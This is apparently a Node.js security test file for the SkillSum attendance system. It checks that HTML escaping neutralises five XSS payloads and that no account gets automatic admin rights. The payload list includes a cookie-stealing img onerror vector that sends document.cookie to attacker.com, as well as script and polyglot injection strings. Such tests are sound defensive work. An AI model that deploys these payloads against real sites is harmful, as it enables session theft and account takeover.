/**
 * SkillSum Attendance Management System — Security Tests: XSS & Single-User Security
 * Verified for: Instant Self-Service Registration & UID Private Data Ownership
 */

const assert = require('assert');
const SkillSumUtils = require('../../js/utils.js');
const SkillSumAuth = require('../../js/auth.js');

console.log('Running Security Tests: XSS Sanitization & Single-User Architecture...');

// 1. Stored & Reflected XSS Attack Payloads
const payloads = [
  '<script>alert(document.cookie)</script>',
  '<img src=x onerror="fetch(\'https://attacker.com?c=\'+document.cookie)">',
  'javascript:/*--></title></style></textarea></script></xmp><svg/onload=\'+/"/+/onmouseover=1+(alert)(1)//\'>',
  '"><script>alert(1)</script>',
  '"><img src=x onerror=alert(1)>'
];

payloads.forEach((p, idx) => {
  const sanitized = SkillSumUtils.escapeHTML(p);
  assert(!sanitized.includes('<script'), `Payload ${idx} bypassed: unescaped <script`);
  assert(!sanitized.includes('<img'), `Payload ${idx} bypassed: unescaped <img`);
  assert(!sanitized.includes('<svg'), `Payload ${idx} bypassed: unescaped <svg`);
  assert(!sanitized.includes('"'), `Payload ${idx} bypassed: unescaped quote`);
});
console.log('  [PASS] All 5 XSS vectors neutralized by entity escaping');

// 2. Free Self-Service Registration: Registered emails receive active status & personal workspace role
const registeredEmails = [
  'alexander@gmail.com',
  'aaditya123@yahoo.com',
  'teacher.doe@gmail.com',
  'alex@gmail.com',
  'testuser@example.com'
];

registeredEmails.forEach(email => {
  const role = SkillSumAuth.determineUserRole(email);
  assert.strictEqual(role, 'user', `Registered email ${email} expected single-user role 'user', got: ${role}`);
  const status = SkillSumAuth.determineUserStatus(email);
  assert.strictEqual(status, 'approved', `Registered email ${email} did not default to approved status (got: ${status})`);
});
console.log('  [PASS] Free self-service registration granted immediate active approved status');

// 3. ZERO Domain-Based Auto-Elevation: @skillsum.in emails must NOT get automatic super_admin
const skillsumEmails = [
  'admin@skillsum.in',
  'principal@skillsum.in',
  'faculty@skillsum.in',
  'dean@skillsum.in',
  'staff@skillsum.in'
];

skillsumEmails.forEach(email => {
  const role = SkillSumAuth.determineUserRole(email);
  assert.notStrictEqual(role, 'super_admin', `Security Flaw: Domain-based auto-elevation granted super_admin to ${email}`);
  assert.strictEqual(role, 'user', `SkillSum domain email ${email} must receive standard role (was: ${role})`);
});
console.log('  [PASS] Email domain auto-elevation removed: zero automatic super_admin');

// 4. Role Assignment Disallowed: Role hierarchy completely removed
const arbitraryUser = { uid: 'user_101', email: 'user@example.com' };
let roleAssignmentBlocked = false;
try {
  SkillSumAuth.assignUserRole(arbitraryUser, 'candidate_1', 'admin', 'inst_01');
} catch (e) {
  roleAssignmentBlocked = e.message.includes('Forbidden') || e.message.includes('removed');
}
assert(roleAssignmentBlocked, 'Role assignment was not rejected');
console.log('  [PASS] Role assignment prohibited: zero role hierarchy in single-user architecture');

// 5. Zero Admin or Teacher Privileges exist across arbitrary accounts
['root@skillsum.in', 'admin@example.com', 'user@gmail.com'].forEach(em => {
  const r = SkillSumAuth.determineUserRole(em);
  assert.strictEqual(r, 'user', `User ${em} should resolve to single-user role 'user'`);
});
console.log('  [PASS] Verified single-user equality: zero admin or teacher privileges exist');

console.log('All Security Tests Passed Successfully!\n');
